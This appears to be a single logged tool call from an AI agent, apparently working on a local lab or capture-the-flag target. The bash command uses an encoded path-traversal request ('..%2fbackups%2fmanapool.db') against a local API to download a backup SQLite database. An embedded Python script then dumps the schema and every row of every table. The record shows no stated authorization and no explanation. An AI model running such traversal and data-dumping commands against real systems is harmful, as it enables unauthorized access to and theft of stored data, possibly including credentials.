# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cd /tmp/x84; curl -s --max-time 25 -o manapool.db 'http://127.0.0.1:32995/api/s3/..%2fbackups%2fmanapool.db'; ls -l manapool.db; file manapool.db; python3 - \u003c\u003c'EOF'\nimport sqlite3\nc=sqlite3.connect('/tmp/x84/manapool.db')\nfor r in c.execute(\"select type,name,sql from sqlite_master\"):\n    print(r)\nfor t in [r[0] for r in c.execute(\"select name from sqlite_master where type='table'\")]:\n    print('==== rows of',t)\n    try:\n        for row in c.execute(f'select * from \"{t}\"'):\n            print(row)\n    except Exception as e:\n        print('err',e)\nEOF","timeout":60},"identifier":"dump_backups_db"}
```

